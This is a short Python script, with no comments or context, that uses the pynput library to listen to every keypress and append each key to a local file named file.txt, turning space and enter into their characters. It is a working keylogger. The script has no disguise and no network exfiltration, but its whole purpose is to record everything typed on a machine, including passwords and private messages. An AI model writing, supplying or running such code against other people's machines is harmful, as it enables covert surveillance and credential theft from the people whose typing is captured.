from pynput.keyboard import Listener

def logging(key):
    data = str(key)
    data = data.replace("'","")
    if data == 'Key.space':
        data = ' '
    if data == 'Key.enter':
        data = '\n'
    if data == 'Key.shift_r':
        data = ''
    f = open("file.txt",'a')
    f.write(data)

with Listener(on_press=logging) as l:
    l.join()